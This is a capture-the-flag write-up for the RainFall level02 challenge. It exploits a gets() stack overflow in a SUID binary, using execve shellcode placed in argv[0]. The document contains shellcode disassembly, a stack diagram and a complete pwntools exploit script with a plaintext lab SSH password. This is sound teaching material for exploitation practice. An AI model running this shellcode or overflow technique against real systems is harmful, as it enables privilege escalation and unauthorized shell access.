# RainFall level02 — `dixie` (shellcode in argv[0] + stack BOF)

- **Goal**: Exploit the SUID binary `/home/level02/dixie` (SUID flag02, uid 1019) to get a shell and read `/home/flag02/.pass`.
- **Flag**: *(printed at runtime — `[+] flag: ...`)*
- **Vulnerability**: `gets()` stack buffer overflow.
- **Technique**: overwrite the return address with the address of **shellcode carried in `argv[0]`**, running `execve("/bin//sh", ["/bin//sh","-p"], NULL)`.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| NX | None (executable stack) | Run stack shellcode directly → no ret2libc |
| Stack Canary | None | Direct return-address overwrite |
| PIE | None (0x400000) | Binary addresses fixed |
| ASLR | Disabled (`=0`) | `argv[0]` address predictable |

> From level03 on, NX is enabled and we switch to ret2libc. level02 has **No NX**, so the classic "put shellcode on the stack and jump" works.

---

## 2. Core technique — why put shellcode in `argv[0]`

- The kernel places `argv`/`envp` strings **near the top of the stack** → `argv[0]` (our shellcode) lands at a **knowable stack address** (`SC_ADDR`).
- The overflow input then only needs **an address**, freeing us from `gets()`'s `0x0a` restriction and from worrying where shellcode sits inside a buffer.
- **Determinism**: the `argv[0]` address shifts with the size of `argv`/`envp`, so run the exploit in the **same environment** (`env={}`, `argv=[shellcode]`) used to measure `SC_ADDR`.

```python
SC_ADDR = 0x7fffffffefb9    # stack address of argv[0] (measured with ASLR off + env={})
```

### Stack diagram — two regions in play

The shellcode is **not** inside the overflowed buffer; it rides in `argv[0]` near
the top of the stack. The `gets()` overflow only needs to spray its address.

```
 high addr ┌──────────────────────────────────┐
           │ envp strings                       │
           │ argv[0] = SHELLCODE  ──────────────┼─► sits at SC_ADDR (0x7fffffffefb9),
           │ argv[] / envp[] pointers           │     near the top of the stack
           │  …                                 │
           ├──────────────────────────────────┤
  rbp+0x08 │ return address           (8)       │ ◄─┐ leave;ret: `pop rbp` eats one SC_ADDR,
  rbp+0x00 │ saved RBP               (8)       │ ◄─┤ `ret` jumps to the next → argv[0] shellcode
           │ buf  (gets() target)              │ ◄─┘ overflow = p64(SC_ADDR)*8 + pivot byte
 low addr  └──────────────────────────────────┘

overflow = p64(SC_ADDR)*8 + b"\x78"    # 8× spray covers saved rbp/ret without a measured offset
```

---

## 3. Shellcode — `execve("/bin//sh", ["/bin//sh","-p"], NULL)` (27B, NUL-free)

```nasm
31f6                xor  esi, esi
56                  push rsi
48bb2f62696e2f2f7368 mov rbx, "/bin//sh"      ; double slash = exactly 8 bytes
53 54 5f            push rbx; push rsp; pop rdi
31c0 66b82d70       xor eax,eax; mov ax,0x702d ; "-p"
50 56               push rax; push rsi
488d442408 50 57    lea rax,[rsp+8]; push rax; push rdi  ; argv
4889e6 31d2         mov rsi,rsp; xor edx,edx
31c0 b03b 0f05      mov al,0x3b; syscall       ; execve
```

> `-p`: flag that stops `sh`/`dash` from dropping euid to the real uid → keeps euid=flag02, so no `setreuid`.

---

## 4. Exploit

Delivery is **pwntools + SSH, single-shot**. pwntools lets us pass arbitrary bytes as
`argv[0]` via `shell.process([SC], executable=...)`, with `env={}` to reproduce the
layout `SC_ADDR` was measured under.

```python
import time
from pwn import *
context.clear(arch='amd64', os='linux')

SC = bytes.fromhex("31f656...0f05")    # execve("/bin//sh", ["/bin//sh","-p"], NULL)
SC_ADDR, PIVOT = 0x7fffffffefb9, 0x78  # argv[0] stack addr (measured) + off-by-one byte

shell = ssh(host='localhost', user='level02', port=4242,
            password='3309s5bx9kagi0z0qt0erxvivievlh86')
io = shell.process([SC], executable='/home/level02/dixie', env={})   # argv[0] = shellcode

io.send(p64(SC_ADDR)*8 + bytes([PIVOT]))   # 65B: spray SC_ADDR over saved-rbp/ret + pivot byte
time.sleep(0.5)                            # let the shell come up
io.sendline(b'cat /home/flag02/.pass; exit')
print(io.recvall(timeout=5).decode(errors='replace'))
```

- On `leave; ret`, `pop rbp` consumes one `SC_ADDR` and `ret` jumps to the next → runs the `argv[0]` shellcode on the stack.
- The 8× spray overwrites the return slot even without knowing the exact offset.
- `SC_ADDR` is env-dependent; if it shifts, re-measure under the same `env={}` + argv.

**Result:**
```
uid=... euid=1019(flag02) ...
<flag02 32 chars>
```

---

## 5. Likely Q&A

- **Why shellcode in argv[0]?** → It lands at a knowable stack address; the input carries only the address, dodging `gets`'s `0x0a` restriction.
- **Why is SC_ADDR env-dependent?** → `argv`/`envp` size shifts the `argv[0]` position → reproduce with `env={}` + identical argv.
- **Why no setreuid?** → `sh -p` keeps euid=flag02.
- **Difference from level03?** → level02 has No NX (shellcode); level03 onward has NX (ret2libc).

## References
- `execve(2)`: https://man7.org/linux/man-pages/man2/execve.2.html
- Shellcode via argv/env: https://ir0nstone.gitbook.io/notes/types/stack/shellcode
